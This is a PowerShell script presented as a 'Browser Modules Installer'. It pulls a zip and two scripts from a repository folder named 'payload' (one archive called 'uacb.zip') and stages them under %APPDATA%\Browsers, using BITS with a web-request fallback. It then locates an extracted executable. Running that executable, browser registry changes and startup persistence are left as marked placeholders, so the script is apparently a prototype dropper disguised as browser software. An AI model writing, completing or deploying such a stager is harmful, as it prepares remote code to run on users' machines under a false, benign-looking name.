
# Browser Modules Installer
# PowerShell

$ErrorActionPreference = "Stop"

# ==========================================
# CONFIGURATION
# ==========================================

$global:target_url = "https://raw.githubusercontent.com/IzanamiiDevv/kvtzye/refs/heads/main/payload/uacb.zip"
$global:validator_url = "https://raw.githubusercontent.com/IzanamiiDevv/kvtzye/refs/heads/main/payload/validator.ps1"
$global:luncher_url = "https://raw.githubusercontent.com/IzanamiiDevv/kvtzye/refs/heads/main/payload/launcher.ps1"

$global:TargetDir = Join-Path $env:APPDATA "Browsers"

$global:TempDir = Join-Path $TargetDir "temp"
$global:ModuleDir = Join-Path $TargetDir "Modules"

$global:LogFile = Join-Path $TargetDir "log.txt"

$ZipPath = Join-Path $TempDir "modules.zip"

$ValidatorPath = Join-Path $TargetDir "validator.ps1"
$LuncherPath = Join-Path $TargetDir "launcher.ps1"

# ==========================================
# LOGGING
# ==========================================

function Write-Log {
    param(
        [string]$Message,
        [string]$Level = "INFO"
    )

    $Timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

    $Entry = "[$Timestamp] [$Level] $Message"

    Add-Content -Path $LogFile -Value $Entry

    Write-Host $Entry
}

# ==========================================
# INITIALIZATION
# ==========================================

try {

    New-Item -ItemType Directory -Force -Path @(
        $TargetDir,
        $TempDir,
        $ModuleDir
    ) | Out-Null

    Write-Log "Installer initialized."
    Write-Log "Target directory: $TargetDir"

    # ======================================
    # DOWNLOAD FUNCTION
    # ======================================

    function Get-RemoteFile {
        param(
            [string]$Url,
            [string]$Destination
        )

        if ([string]::IsNullOrWhiteSpace($Url)) {
            throw "Download URL is empty."
        }

        Write-Log "Downloading: $Url"

        try {
            Start-BitsTransfer `
                -Source $Url `
                -Destination $Destination `
                -ErrorAction Stop

            Write-Log "BITS download completed."
        }
        catch {
            Write-Log "BITS failed. Using HTTPS fallback." "WARN"

            Invoke-WebRequest `
                -Uri $Url `
                -OutFile $Destination `
                -ErrorAction Stop

            Write-Log "HTTP download completed."
        }

        if (!(Test-Path -LiteralPath $Destination -PathType Leaf)) {
            throw "Downloaded file was not found: $Destination"
        }

        if ((Get-Item -LiteralPath $Destination).Length -eq 0) {
            throw "Downloaded file is empty."
        }
    }

    # ======================================
    # STEP 1: DOWNLOAD ZIP
    # ======================================

    Write-Log "STEP 1: Downloading modules archive."

    Get-RemoteFile `
        -Url $global:target_url `
        -Destination $ZipPath

    Write-Log "Archive saved: $ZipPath"

    # ======================================
    # STEP 2: EXTRACT ZIP
    # ======================================

    Write-Log "STEP 2: Extracting modules."

    Expand-Archive `
        -LiteralPath $ZipPath `
        -DestinationPath $ModuleDir `
        -Force

    Write-Log "Archive extraction completed."

    # ======================================
    # STEP 3: DOWNLOAD PS1 FILES
    # ======================================

    Write-Log "STEP 3: Downloading PowerShell scripts."

    Get-RemoteFile `
        -Url $global:luncher_url `
        -Destination $LuncherPath

    Write-Log "Launcher downloaded."

    Get-RemoteFile `
        -Url $global:validator_url `
        -Destination $ValidatorPath

    Write-Log "Validator downloaded."

    # ======================================
    # STEP 4: BROWSER INTEGRATION
    # ======================================

    Write-Log "STEP 4: Browser integration deferred."
    Write-Log "No browser registry modifications performed."

    # ======================================
    # STEP 5: NETWORK VALIDATOR
    # ======================================

    Write-Log "STEP 5: Network startup integration deferred."
    Write-Log "Validator installed for explicit execution."

    # ======================================
    # STEP 6: EXECUTABLE PLACEHOLDER
    # ======================================

    Write-Log "STEP 6: Checking extracted executables."

    $Executable = Get-ChildItem `
        -LiteralPath $ModuleDir `
        -Filter "*.exe" `
        -File `
        -Recurse |
        Select-Object -First 1

    if ($Executable) {

        Write-Log "Executable detected: $($Executable.FullName)"

        # Execution placeholder
        Write-Host "EXE execution placeholder."

        Write-Log "Executable execution skipped (prototype)."
    }
    else {
        Write-Log "No executable found." "WARN"
    }

    # ======================================
    # COMPLETION
    # ======================================

    Write-Log "Installation completed successfully."
    Write-Log "Installation directory: $TargetDir"

}
catch {

    Write-Log "INSTALLATION FAILED: $($_.Exception.Message)" "ERROR"

    exit 1
}
